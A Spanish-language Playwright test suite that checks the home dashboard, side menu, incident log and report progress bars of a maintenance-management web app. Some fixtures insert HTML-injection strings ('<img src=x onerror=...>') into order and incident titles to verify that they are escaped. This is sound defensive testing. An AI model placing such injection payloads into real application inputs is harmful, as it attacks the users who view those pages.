        // Una entrega de turno a medias va de primera y su toque lleva a ella.
        await p.evaluate(() => { showPanel('inicio'); inicioAbrirReporte('entregaTurno'); }); await p.waitForTimeout(600);
        await p.fill('#et_novedadesTurno', 'Fuga en la línea verde', { timeout: 5000 }); await p.waitForTimeout(500);
        // Y al marcar una actividad, el avance sube al volver.
        await p.evaluate(() => _invalidarCacheHoja('CronogramaRegistros'));
        fake.hoja(id, 'CronogramaRegistros').push([DIA, 'T', 'ad1', 'SI']);
        await p.evaluate(() => showPanel('inicio'));
        await p.waitForFunction(() => /3 de/.test(document.querySelector('#accesoReporteBtn .portada-hero-avance')?.textContent || ''), null, { timeout: 5000 }).catch(() => {});
        out.despues = await tablero(p);
        out.entrega = await ir(0);
        out.aEntrega = await p.evaluate(() => { const r = document.getElementById('cronEntregaTurnoWrap').getBoundingClientRect(); return r.top < innerHeight / 2; });
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        // Todo hecho, y después sin señal: no se dice que todo está al día.
        const { ctx, p, errs, red } = await entrar(cel, 'zipaquira', 'operario', DIA + 'T10:20:00-05:00', async (fake, id, p) => {
          const medidos = await p.evaluate(() => _reportesMedidos().map(r => [r.hoja, r.equipo, r.equipos()]));
          medidos.forEach(([h, eq, lista]) => fake.crear(id, h, hoja(eq || '', (eq ? lista : ['']).map(e => [DIA, '10:00 a.m.', e]))));
        });
        await p.evaluate(() => { allOrdenes = []; showPanel('inicio'); }); await listo(p);
        const out = { calma: await tablero(p) };
        red.falla = true;
        await p.clock.setFixedTime(new Date(DIA + 'T10:45:00-05:00'));
        await p.evaluate(() => renderTableroInicio()); await listo(p);
        out.sinSenal = await tablero(p);
        // Antes de entrar a una sede: el banner y la invitación, sin tablero.
        out.sinSede = await p.evaluate(() => { operacionAutenticada = false; renderKpisInicio(); const r = [!!document.querySelector('.inicio-banner').offsetHeight, !!document.getElementById('inicioTablero').offsetHeight, document.getElementById('saludoInicio').innerText.includes('Elige una operación')]; operacionAutenticada = true; return r; });
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const out = { errs: [] };
        await Promise.all(['peru', 'zipaquira2', 'soacha'].map(async sede => {
          const { ctx, p, errs, fake } = await entrar({ viewport: { width: 1366, height: 800 } }, sede, 'operario', DIA + 'T10:20:00-05:00', (fake, id) => {
            if (sede === 'peru') fake.crear(id, 'LecturasSecadores', hoja('Equipo', [['2026-12-10', '', 'SCA2'], [DIA, '', 'SCA1']]));
          });
          await p.evaluate(() => { allOrdenes = [{ id: 'O2', NumeroOrden: 'OT-15', Estado: 'Pendiente' }]; showPanel('inicio'); }); await listo(p);
          out[sede] = await tablero(p);
          out[sede].accesos = await p.evaluate(() => [...document.querySelectorAll('#accesosInicio button')].filter(x => x.offsetParent).map(x => x.querySelector('.acceso-titulo').textContent).join(','));
          await p.click('#accesoReporteBtn'); await p.waitForTimeout(300);
          // El empalme abre su primera pestaña al terminar de cargar: se espera a que la dirección la diga.
          if (sede === 'zipaquira2') await p.waitForFunction(() => location.hash.split('/').length > 2, null, { timeout: 8000 }).catch(() => {});
          out[sede].abre = await p.evaluate(() => location.hash);
          out.errs.push(...errs);
          await ctx.close();
        }));
        return out;
      })(),
    ]);
    check('Inicio: la tarjeta del turno dice la ventana y cuántas actividades llevan respuesta, igual que Reportes', /^Reporte de esta hora Turno 1 · Martes 29\/12 Ventana 10:00 – 11:00 2 de \d+ actividades$/.test(z1.tablero.turno)
      && z1.tablero.turno.endsWith(z1.enReportes), [z1.tablero.turno, z1.enReportes]);
    check('Inicio: "Por hacer" va de lo más urgente a lo menos: la ventana de ahora, la orden urgente, lo de hoy y los avisos', JSON.stringify(z1.tablero.hacer) === JSON.stringify([
      'Faltan 2 reportes en esta ventana Compresores (3 de 7) y Drycoolers (0 de 4). Hasta las 11:00 a. m.', '1 orden urgente sin cerrar OT-14 · <img src=x onerror="window._mal=1">Fuga', '1 reporte por hacer hoy Bombas de Vacío (1 de 2)', '3 notificaciones sin leer'])
      && z1.tablero.tonos === 'peligro,peligro,alerta,info' && z1.escapado.join() === '0,0', [z1.tablero, z1.escapado]);
    check('Inicio: cada cosa lleva a lo suyo (varios reportes a la portada, uno solo a su formulario, la orden a su detalle)',
      JSON.stringify([z1.ventana, z1.orden, z1.unReporte, z1.avisos, z1.turno]) === JSON.stringify(['#/cronograma true', '#/orden/OT-14', '#/cronograma/z1vac false', 'flex', '#/cronograma/temporal']), [z1.ventana, z1.orden, z1.unReporte, z1.avisos, z1.turno]);
    check('Inicio: mientras lee cómo van los reportes lo dice, y Reportes usa esa misma lectura', z1.cargando === 'Mirando qué reportes faltan…' && z1.lecturas === 1, [z1.cargando, z1.lecturas]);
    check('Inicio: la entrega de turno a medias va de primera y lleva a ella; al marcar una actividad el avance sube', /^Entrega de turno sin terminar Falta guardarlo\. Quedó aquí a las 10:20/.test(z1.despues.hacer[0])
      && /3 de \d+ actividades$/.test(z1.despues.turno) && z1.entrega === '#/cronograma/temporal false' && z1.aEntrega, [z1.despues, z1.entrega, z1.aEntrega]);
    check('Inicio (celular): cabe a 360 px con una letra más ancha, los indicadores van en una fila y todo se atina con el dedo', z1.medidas.join() === '0,1,0,0', z1.medidas);
    check('Inicio: con todo hecho lo dice; sin señal no dice que está al día', calma.calma.hacer.join() === 'Nada urgente por hacer Los reportes de esta hora y las órdenes urgentes están al día.' && calma.calma.tonos === 'ok'
      && /^Sin órdenes urgentes ni avisos No se pudo revisar/.test(calma.sinSenal.hacer.join()) && calma.sinSenal.tonos === '' && !/ de \d+ actividades/.test(calma.sinSenal.turno), [calma.calma, calma.sinSenal]);
    check('Inicio: antes de entrar a una sede, el banner y la invitación a elegirla', calma.sinSede.join() === 'true,false,true', calma.sinSede);
    check('Inicio en las demás sedes: reportes de hoy en Perú, el empalme en Zipaquirá 2 y las órdenes donde no hay reportes',
      /^Reportes de hoy Martes 29\/12 Equipos de la sala 1 de 8 reportes$/.test(otras.peru.turno) && otras.peru.abre === '#/cronograma' && /^Empalme de entrega .+Recepción de equipos/.test(otras.zipaquira2.turno) && otras.zipaquira2.abre === '#/empalme/recepcion'
      && otras.soacha.turno === 'Órdenes de trabajo Martes 29/12 1 orden por ejecutar' && otras.soacha.abre === '#/pendientes' && otras.soacha.accesos === '' && otras.peru.accesos === 'Mis pendientes', otras);
    check('Inicio, tablero del turno: sin errores de JS', [z1.errs, calma.errs, otras.errs].flat().length === 0, [z1.errs, calma.errs, otras.errs]);
  }
  // El menú lateral cabe casi en una pantalla: las opciones por grupo, con el
  // color y el dibujo de las portadas, y las otras sedes plegadas (v264).
  {
    const { devices } = require('playwright');
    const abrir = async (opc, sede, rol, entro = true) => {
      const ctx = await b.newContext({ serviceWorkers: 'block', timezoneId: 'America/Bogota', ...opc });
      const fake = sheetsEnMemoria();
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(700);
      await p.evaluate(([s, rol, entro]) => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'a@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = entro; sidebarGrupoExpandido.operaciones = !entro; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        _aplicarRolUI(); document.body.classList.add('autenticado'); showPanel('inicio'); renderSidebarOperaciones(); toggleSidebarMovil(true);
        window._menuTxt = () => [...document.querySelectorAll('#sidebarOperaciones .menu-opcion')].filter(x => x.offsetParent).map(x => x.querySelector('.menu-nombre').textContent).join(', ');
      }, [sede, rol, entro]);
      await p.waitForTimeout(450);
      return { ctx, p, errs };
    };
    const cel = { ...devices['iPhone 13'], viewport: { width: 390, height: 790 } };
    const [celAdmin, celOper, pcAdmin, fuera] = await Promise.all([
      (async () => {
        const { ctx, p, errs } = await abrir(cel, 'zipaquira', 'admin');
        const r = await p.evaluate(async () => {
          const espera = ms => new Promise(x => setTimeout(x, ms));
          const m = document.getElementById('sidebarOperaciones'), q = s => [...m.querySelectorAll(s)];
          const r = { pantallas: m.scrollHeight / m.clientHeight, sobra: m.scrollWidth - m.clientWidth, opciones: _menuTxt() };
          r.titulos = q('.menu-titulo').map(x => x.textContent.trim()).join(', ');
          r.porFila = q('.menu-mosaico')[0].querySelectorAll('.menu-opcion').length && new Set([...q('.menu-mosaico')[0].children].map(x => Math.round(x.getBoundingClientRect().left))).size;
          r.colores = new Set(q('.menu-icono').map(x => getComputedStyle(x).backgroundColor)).size;
          r.bajos = q('.menu-fila, .menu-opcion, .menu-sede').filter(x => x.getBoundingClientRect().height < 44).map(x => x.textContent.trim());
          r.cortados = q('.menu-nombre').filter(x => x.scrollWidth > x.clientWidth + 1 || (x.closest('.menu-rapido') && x.offsetHeight > 26)).map(x => x.textContent.trim());
          // Las otras sedes: plegadas, y al tocar la activa salen sin cerrar el menú.
          const sedes = () => q('[data-onclick^="seleccionarOperacion"]').map(x => x.textContent.trim());
          r.antes = sedes().length;
          q('[data-grupo="operaciones"]')[0].click(); await espera(60);
          r.sedes = sedes().join(', '); r.sigue = m.classList.contains('abierto');
          q('[data-onclick^="seleccionarOperacion"]')[0].click(); await espera(60);
          r.clave = document.querySelector('#claveSedeInput')?.closest('form').textContent.replace(/\s+/g, ' ').trim().slice(0, 24);
          document.querySelector('.ventana-fondo [data-accion="cancelar"]')?.click();
          sidebarToggleGrupo('operaciones'); r.plegadas = sedes().length;
          // Cada opción lleva a lo suyo y queda marcada.
          r.lleva = [];
          for (const nombre of _menuTxt().split(', ')) {
            toggleSidebarMovil(true);
            const op = q('.menu-opcion').find(x => x.querySelector('.menu-nombre').textContent === nombre);
            op.click(); await espera(60);
            const marcada = q('.menu-opcion[aria-current="page"] .menu-nombre').map(x => x.textContent).join('+');
            r.lleva.push(nombre + '>' + document.querySelector('.panel.active')?.id.replace('panel-', '') + (marcada === nombre ? '' : ' (marca ' + marcada + ')'));
          }
          return r;
        });
        await ctx.close(); return { ...r, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await abrir(cel, 'zipaquira2', 'operario');
        const r = await p.evaluate(() => {
          const m = document.getElementById('sidebarOperaciones');
          const r = { pantallas: m.scrollHeight / m.clientHeight, opciones: _menuTxt() };
          usuarioRol = 'editor'; _aplicarRolUI(); r.editor = _menuTxt();
          usuarioRol = 'operario'; operacionActual = 'antioquia'; _aplicarRolUI(); r.antioquia = _menuTxt();
          return r;
        });
        await ctx.close(); return { ...r, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await abrir({ viewport: { width: 1366, height: 820 } }, 'zipaquira', 'admin');
        const r = await p.evaluate(() => {
          const m = document.getElementById('sidebarOperaciones'), ops = [...m.querySelectorAll('.menu-opcion')].map(x => x.getBoundingClientRect());
          sidebarToggleGrupo('operaciones');
          const montados = [...m.querySelectorAll('.menu-sedes .menu-nombre')].filter(x => x.scrollWidth > x.clientWidth + 1).map(x => x.textContent.trim()).join();
          sidebarToggleGrupo('operaciones');
          return { montados, columnas: new Set(ops.map(x => Math.round(x.left))).size, pantallas: m.scrollHeight / m.clientHeight, sobra: m.scrollWidth - m.clientWidth, minimo: Math.min(...ops.map(x => x.height)), rol: m.tagName + ' ' + m.getAttribute('aria-label') };
        });
        await ctx.close(); return { ...r, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await abrir(cel, 'zipaquira', 'operario', false);
        const r = await p.evaluate(() => ({ opciones: _menuTxt(), sedes: document.querySelectorAll('#sidebarOperaciones [data-onclick^="seleccionarOperacion"]').length, total: Object.keys(OPERACIONES).length, titulo: document.querySelector('#sidebarOperaciones .menu-titulo').textContent }));
        await ctx.close(); return { ...r, errs };
      })(),
    ]);
    const errsMenu = [celAdmin, celOper, pcAdmin, fuera].flatMap(x => x.errs);
    check('Menú lateral (celular): todas las opciones del admin en poco más de una pantalla, por grupos, de a tres y con su color',
      celAdmin.pantallas < 1.15 && celAdmin.sobra <= 0 && celAdmin.porFila === 3 && celAdmin.colores >= 7 && celAdmin.titulos === 'Órdenes, Operación, Más, Herramientas'
      && celAdmin.opciones === 'Nueva Orden, Pendientes, Realizadas, Todas las Órdenes, Histórico por Equipo, Dashboard, Reportes, Novedades, Variables, Inventario, Plan de Mantenimiento, Configuración, Ideas y mejoras, Proyectos' && !errsMenu.length, { ...celAdmin, errsMenu });
    check('Menú lateral (celular): nada mide menos de 44 px de alto ni se corta', !celAdmin.bajos.length && !celAdmin.cortados.length, { bajos: celAdmin.bajos, cortados: celAdmin.cortados });
    check('Menú lateral: las otras sedes van plegadas; tocar la activa las muestra sin cerrar el menú, y cada una pide su clave',
      celAdmin.antes === 0 && celAdmin.sedes.split(', ').length === 5 && !/^O-I ZIPAQUIRA(,|$)/.test(celAdmin.sedes) && celAdmin.sigue && /^Entrar a /.test(celAdmin.clave) && celAdmin.plegadas === 0,
      { antes: celAdmin.antes, sedes: celAdmin.sedes, sigue: celAdmin.sigue, clave: celAdmin.clave, plegadas: celAdmin.plegadas });
    check('Menú lateral: cada opción abre su pantalla y queda marcada',
      celAdmin.lleva.join() === 'Nueva Orden>nueva,Pendientes>pendientes,Realizadas>realizadas,Todas las Órdenes>lista,Histórico por Equipo>historico,Dashboard>dashboard,Reportes>cronograma,Novedades>novedades,Variables>variables,Inventario>inventario,Plan de Mantenimiento>planmantenimiento,Configuración>configuracion,Ideas y mejoras>mejoras,Proyectos>proyectos', celAdmin.lleva);
    check('Menú lateral: cada rol ve lo suyo; Proyectos, solo el admin, y Variables solo donde hay reportes técnicos',
      celOper.opciones === 'Pendientes, Realizadas, Todas las Órdenes, Histórico por Equipo, Reportes, Empalme de entrega, Novedades, Variables, Inventario, Plan de Mantenimiento, Ideas y mejoras'
      && /Dashboard/.test(celOper.editor) && !/Proyectos|Nueva Orden/.test(celOper.editor) && !/Variables|Empalme|Proyectos/.test(celOper.antioquia) && celOper.pantallas <= 1.05, celOper);
    check('Menú lateral (computador): una lista de renglones, sin barra de lado y sin nombres montados en el candado', pcAdmin.montados === '' && pcAdmin.columnas === 1 && pcAdmin.sobra <= 0 && pcAdmin.minimo >= 34 && pcAdmin.pantallas < 1.2 && pcAdmin.rol === 'NAV Menú', pcAdmin);
    check('Menú lateral: antes de entrar a una sede, solo la lista para elegirla', fuera.opciones === '' && fuera.sedes === fuera.total && fuera.titulo === 'Elige una operación', fuera);
  }
  // Novedades: los días sin novedades en una franja, "Nuevo informe" siempre
  // a la vista y la lista desde la primera pantalla; las gráficas aparte (v265).
  {
    const { devices } = require('playwright');
    const abrir = async (opc, rol, n = 24) => {
      const ctx = await b.newContext({ serviceWorkers: 'block', timezoneId: 'America/Bogota', ...opc });
      const fake = sheetsEnMemoria();
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
      await p.clock.setFixedTime(new Date('2026-12-29T10:20:00-05:00'));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(700);
      const [id, cols] = await p.evaluate(rol => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'a@x', initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        _aplicarRolUI(); document.body.classList.add('autenticado'); window.confirmarAccion = async () => true;
        return [GOOGLE_CONFIG.spreadsheetId, NOVEDADES_COLS];
      }, rol);
      const filas = Array.from({ length: n }, (_, i) => { const o = { Codigo: ['INF-OI', 'INF-SA', 'INF-EXT'][i % 3] + '-2026-' + String(i + 1).padStart(2, '0'), Titulo: i === 23 ? 'Falla <img src=x onerror="window._malo=1"> del secador' : 'Novedad número ' + (i + 1), FechaEvento: '2026-' + String(1 + Math.floor(i / 2)).padStart(2, '0') + '-' + (i % 2 ? '18' : '06'), TiempoTotalMin: String([8, 25, 95][i % 3]), ElaboradoNombre: 'Ana Prueba', InformeDriveFileId: i % 3 ? '' : 'X', Estado: 'Activa' }; return cols.map(c => o[c] || ''); });
      fake.crear(id, 'Novedades', [cols, ...filas]);
      fake.crear(id, 'RachaNovedades', [['Fecha', 'RegistradoPor'], ['2026-12-06', 'Ana Prueba']]);
      await p.evaluate(() => showPanel('novedades')); await p.waitForTimeout(700);
      return { ctx, p, errs };
    };
    const cel = { ...devices['iPhone 13'], viewport: { width: 390, height: 790 } };
    const [adm, oper, pc] = await Promise.all([
      (async () => {
        const { ctx, p, errs } = await abrir(cel, 'admin');
        const r = await p.evaluate(async () => {
          const espera = ms => new Promise(x => setTimeout(x, ms)), $ = s => document.querySelector(s), caja = s => $(s).getBoundingClientRect();
          const r = { dias: $('.nov-racha summary').innerText.replace(/\s+/g, ' ').trim(), altoDias: Math.round(caja('.nov-racha').height), primera: Math.round(caja('#novTbody tr').top), sobra: document.documentElement.scrollWidth - innerWidth };
          const ficha = document.querySelectorAll('#novTbody tr')[0];
          r.ficha = ficha.innerText.replace(/\s+/g, ' ').trim(); r.malo = !!window._malo || !!ficha.querySelector('img');
          r.rotulos = [...ficha.children].filter(td => !['none', 'normal'].includes(getComputedStyle(td, '::before').content)).length;
          r.resumen = [$('#novResumen').textContent, $('#novQuitarFiltros').hidden];
          r.graficasAlAbrir = !!window._chartNovTipoBarras;
          // Al bajar, la barra queda bajo el encabezado, con el informe nuevo.
          scrollTo(0, 900); await espera(80);
          const nuevo = [...document.querySelectorAll('.nov-barra .btn')][0].getBoundingClientRect();
          r.barra = Math.round(caja('.nov-barra').top - caja('.app-header').bottom); r.nuevo = [nuevo.height >= 44, nuevo.top > 0 && nuevo.bottom < 200, document.elementFromPoint(nuevo.left + 20, nuevo.top + 20)?.closest('.btn')?.dataset.onclick];
          scrollTo(0, 0);
          // Filtros: cuentan, se quitan, y el buscador general llega a la lista aunque estén puestos.
          $('#novFiltroTipo').value = 'INF-SA'; filtrarNovedadesUI(); r.filtrada = [$('#novResumen').innerText, document.querySelectorAll('#novTbody tr').length, $('#novQuitarFiltros').hidden];
          $('#novQuitarFiltros').click(); r.quitada = [$('#novResumen').textContent, $('#novFiltroTipo').value];
          $('#novFiltroMes').value = '03'; novVerVista('graficas'); _clicResultadoBusqueda('novedad', 'INF-OI-2026-01'); await espera(250);
          r.buscada = [$('#novResumen').innerText, $('#novInformes').hidden, $('#novFiltroMes').value]; novQuitarFiltros();
          return r;
        });
        // El consolidado desde la lista lleva las gráficas, dibujadas y completas.
        r.consolidado = await p.evaluate(async () => {
          window.print = () => { window._imprimio = true; };
          const antes = Chart.defaults.animation;
          await generarInformeConsolidado(); await new Promise(x => setTimeout(x, 300));
          const imgs = [...document.querySelectorAll('#novedadesInformeImprimible img[src^="data:image/png"]')].slice(0, 7);
          const conTinta = await Promise.all(imgs.map(async i => { await i.decode(); const c = document.createElement('canvas'); c.width = i.naturalWidth; c.height = i.naturalHeight; const x = c.getContext('2d'); x.drawImage(i, 0, 0); const d = x.getImageData(0, 0, c.width, c.height).data; let n = 0; for (let k = 3; k < d.length; k += 4) if (d[k]) n++; return c.width > 100 && n > 500; }));
          return { imagenes: conTinta.join(), oculta: document.getElementById('novGraficas').hidden, imprimio: !!window._imprimio, animacion: Chart.defaults.animation === antes };
        });
        r.vistas = await p.evaluate(async () => {
          const v = () => [document.getElementById('novInformes').hidden, document.getElementById('novGraficas').hidden, document.querySelector('[data-novvista][aria-pressed="true"]').textContent].join('|');
          document.querySelector('[data-novvista="graficas"]').click(); await new Promise(x => setTimeout(x, 400)); const g = v(), ancho = document.getElementById('chartNovTipoBarras').getBoundingClientRect().width;
          document.querySelector('[data-novvista="informes"]').click(); return [g, ancho > 200, v()];
        });
        // Registrar una fecha reinicia los días.
        r.racha = await p.evaluate(async () => {
          document.querySelector('.nov-racha summary').click();
          document.getElementById('novRachaFecha').value = '2026-12-28'; await registrarNovedadRacha();
          return document.querySelector('.nov-racha summary').innerText.replace(/\s+/g, ' ').trim() + ' | ' + document.getElementById('novRachaHistorial').innerText.replace(/\s+/g, ' ');
        });
        await ctx.close(); return { ...r, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await abrir({ ...cel, viewport: { width: 360, height: 760 } }, 'operario', 0);
        const r = await p.evaluate(() => {
          const ve = s => { const e = document.querySelector(s); return !!e && e.getClientRects().length > 0; };
          document.querySelector('.nov-racha').open = true;
          return { nuevo: ve('.nov-barra .btn'), registrar: ve('.nov-racha-form'), historial: /06\/12\/2026/.test(document.getElementById('novRachaHistorial').innerText), vacio: document.getElementById('novTablaWrap').innerText.replace(/\s+/g, ' ').trim(), sobra: document.documentElement.scrollWidth - innerWidth };
        });
        await ctx.close(); return { ...r, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await abrir({ viewport: { width: 1366, height: 820 } }, 'admin');
        const r = await p.evaluate(() => ({ primera: Math.round(document.querySelector('#novTbody tr').getBoundingClientRect().top), columnas: document.querySelectorAll('.nov-tabla th').length, lado: document.querySelector('#novInformes .card-body').scrollWidth - document.querySelector('#novInformes .card-body').clientWidth, filtros: new Set([...document.querySelectorAll('.nov-filtros > *')].map(x => Math.round(x.getBoundingClientRect().top))).size }));
        await ctx.close(); return { ...r, errs };
      })(),
    ]);
    check('Novedades (celular): los días van en una franja y la lista empieza en la primera pantalla, cada informe en una ficha sin rótulos',
      adm.dias === '23 días sin novedades Desde el 06/12/2026' && adm.altoDias < 90 && adm.primera < 440 && adm.sobra <= 0 && adm.rotulos === 0
      && /^INF-EXT-2026-24 .*18\/12\/2026/.test(adm.ficha) && /95 min/.test(adm.ficha) && !adm.malo && adm.resumen.join() === '24 informes,true', adm);
    check('Novedades: al bajar por la lista, "Nuevo informe" sigue a la vista', adm.barra >= 0 && adm.barra <= 12 && adm.nuevo.join() === 'true,true,abrirModalNovedad()', [adm.barra, adm.nuevo]);
    check('Novedades: los filtros dicen cuántos quedan y se quitan de un toque; el buscador general llega a la lista aunque estén puestos',
      adm.filtrada.join() === '8 de 24,8,false' && adm.quitada.join() === '24 informes,' && adm.buscada.join() === '1 de 24,false,', [adm.filtrada, adm.quitada, adm.buscada]);
    check('Novedades: las gráficas se dibujan al verlas', !adm.graficasAlAbrir && adm.vistas.join() === 'true|false|Gráficas,true,false|true|Informes', [adm.graficasAlAbrir, adm.vistas]);
    check('Novedades: el consolidado pedido desde la lista lleva las 7 gráficas dibujadas', adm.consolidado.imagenes === 'true,true,true,true,true,true,true' && adm.consolidado.oculta && adm.consolidado.imprimio && adm.consolidado.animacion, adm.consolidado);
    check('Novedades: registrar una fecha reinicia los días ("1 día") y queda en el historial', /^1 día sin novedades Desde el 28\/12\/2026 \| .*28\/12\/2026.*06\/12\/2026/.test(adm.racha), adm.racha);
    check('Novedades: el operario ve la lista y las fechas, sin los botones del admin; sin informes lo dice', !oper.nuevo && !oper.registrar && oper.historial && /^Todavía no hay informes/.test(oper.vacio) && oper.sobra <= 0, oper);
    check('Novedades (computador): tabla completa sin barra de lado y los filtros en una fila', pc.primera < 420 && pc.columnas === 7 && pc.lado <= 0 && pc.filtros === 1, pc);
    check('Novedades: sin errores de JS', [adm.errs, oper.errs, pc.errs].flat().length === 0, [adm.errs, oper.errs, pc.errs]);
  }
  // La barra de avance de adentro de cada reporte (v266): cuántos equipos van
  // y cuáles faltan; al guardar uno sube y dice cuál sigue.
  {
    const { devices } = require('playwright');
    const DIA = '2026-12-29', AYER = '2026-12-28', VIEJO = '2026-12-10';
    const entrar = async (opc, sede, hora, reportes = {}, red = { falla: false }) => {
      const fake = sheetsEnMemoria();
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...opc });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', r => (red.falla ? r.abort() : fake.route(r)));
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
      await p.clock.setFixedTime(new Date(hora));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      const id = await p.evaluate(s => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones(); _cacheFilasPorHoja = null;
        return GOOGLE_CONFIG.spreadsheetId;
      }, sede);
      const lista = await p.evaluate(() => _reportesConAvance().map(r => [r.clave, r.hoja, r.equipo, r.equipos()]));
      // reportes: { clave: equipos => [[fecha, hora, equipo]…] }; las demás hojas, vacías.
      lista.forEach(([clave, h, eq, equipos]) => fake.crear(id, h, [['Codigo', 'Fecha', 'Hora', 'Tecnico', ...(eq ? [eq] : []), 'Estado'],
        ...(reportes[clave]?.(equipos) || []).map(([f, hh, e], i) => ['X' + i, f, hh, 'Ana Prueba', ...(eq ? [e] : []), 'Activo'])]));
      await p.evaluate(() => { showPanel('cronograma'); }); await p.waitForTimeout(300);
      return { ctx, p, errs, fake, id, red };
    };
    const abrir = async (p, clave) => { await p.evaluate(k => cronMostrarSubTab(k), clave); await p.waitForTimeout(700); };
    const barra = p => p.evaluate(() => { const c = document.querySelector('#panel-cronograma .inv-subpanel.active > .avance-reporte');
      return c && { cuenta: c.querySelector('.avance-cuenta').innerText, cuando: c.querySelector('.avance-cuando').innerText, ancho: c.querySelector('.portada-hero-barra > span').style.width,
        listos: [...c.querySelectorAll('.avance-equipo.hecho')].map(x => x.firstChild.nextSibling.textContent).join(), faltan: [...c.querySelectorAll('button.avance-equipo.falta')].map(x => x.innerText).join(),
        quedaron: [...c.querySelectorAll('span.avance-equipo:not(.hecho)')].map(x => x.firstChild.textContent).join(), nota: c.querySelector('.avance-nota')?.innerText || '', ver: c.querySelector('.avance-equipo.ver')?.innerText || '' }; });
    const cel = { ...devices['iPhone 13'], viewport: { width: 360, height: 740 } };
    const [z1, cerrada, dias, z2, peru] = await Promise.all([
      (async () => {
        const { ctx, p, errs, fake, red } = await entrar(cel, 'zipaquira', DIA + 'T10:20:00-05:00', {
          compresores: eq => [...eq.map(e => [AYER, '10:00 a.m.', e]), ...eq.slice(0, 3).map(e => [DIA, '10:00 a.m.', e]), [DIA, '6:00 a.m.', eq[3]]],
        });
        await abrir(p, 'compresores');
        const out = { abre: await barra(p), titulo: await p.evaluate(() => document.querySelector('#panel-cronograma .portada-nombre').textContent) };
        await p.tap('.avance-equipo.falta >> nth=1'); await p.waitForTimeout(300);
        out.elegido = await p.evaluate(() => [document.getElementById('rc_compresor').value, document.getElementById('rc_hora').value, !!document.querySelector('#rc_camposMediciones input'), document.querySelector('.avance-equipo[aria-pressed="true"]').innerText].join('|'));
        // Con mediciones escritas, pasar a otro equipo se pregunta.
        out.pregunta = await p.evaluate(async () => {
          document.querySelector('#rc_camposMediciones input').value = '5';
          const dichos = [], o = window.confirmarAccion; let si = false;
          window.confirmarAccion = async x => { dichos.push(x.titulo + ' ' + x.texto); return si; };
          await avanceElegirEquipo('compresores', 'Compresor de Baja Presión #4'); const a = document.getElementById('rc_compresor').value;
          si = true; await avanceElegirEquipo('compresores', 'Compresor de Baja Presión #4'); const b = document.getElementById('rc_compresor').value;
          window.confirmarAccion = o; return [dichos.length, dichos[0], a, b].join('|');
        });
        // Guardar: sube de una vez, aunque después no se pueda volver a leer la lista.
        out.guardado = await p.evaluate(async () => {
          document.getElementById('rc_tecnico').selectedIndex = 1; document.getElementById('rc_estadoHoraFecha').selectedIndex = 1;
          document.querySelectorAll('#rc_camposMediciones [data-campo-col]').forEach(c => { const el = c.querySelector('input, select'); if (el?.tagName === 'SELECT') el.selectedIndex = 1; else if (el) el.value = '10'; });
          window._revisarFueraDeRangoReporte = async () => ({ ok: true, columnas: {}, cuantos: 0 }); window._confirmarHorometro = async () => true; window._sincronizarHorasDesdeReporte = async () => '';
          const o = window._leerReportesTecnicos; window._leerReportesTecnicos = async () => { throw new Error('sin señal'); };
          await guardarReporteCompresor(); window._leerReportesTecnicos = o;
          const pie = document.querySelector('#cronSub-compresores .avance-pie');
          return [document.getElementById('rc_msg').textContent, pie.querySelector('.avance-cuenta').innerText, pie.querySelector('.portada-hero-barra > span').style.width, pie.querySelector('button').innerText];
        });
        out.despues = await barra(p);
        await p.tap('.avance-pie button'); await p.waitForTimeout(300);
        out.sigue = await p.evaluate(() => [document.getElementById('rc_compresor').value, !!document.querySelector('.avance-pie')].join('|'));
        // Cabe, hasta con una letra más ancha.
        out.seSale = await p.evaluate(() => { const f = document.createElement('style'); f.textContent = '#panel-cronograma * { font-family: "DejaVu Sans", Verdana, sans-serif !important; }'; document.head.append(f);
          const c = document.querySelector('#cronSub-compresores > .avance-reporte'); const r = [document.documentElement.scrollWidth - innerWidth, c.scrollWidth - c.clientWidth, [...c.querySelectorAll('button')].filter(x => x.offsetHeight < 44).length].join(); f.remove(); return r; });
        // Otro técnico reporta el que falta: llega solo, sin señal se queda como está.
        const h = fake.hoja(await p.evaluate(() => GOOGLE_CONFIG.spreadsheetId), 'ReporteCompresores');
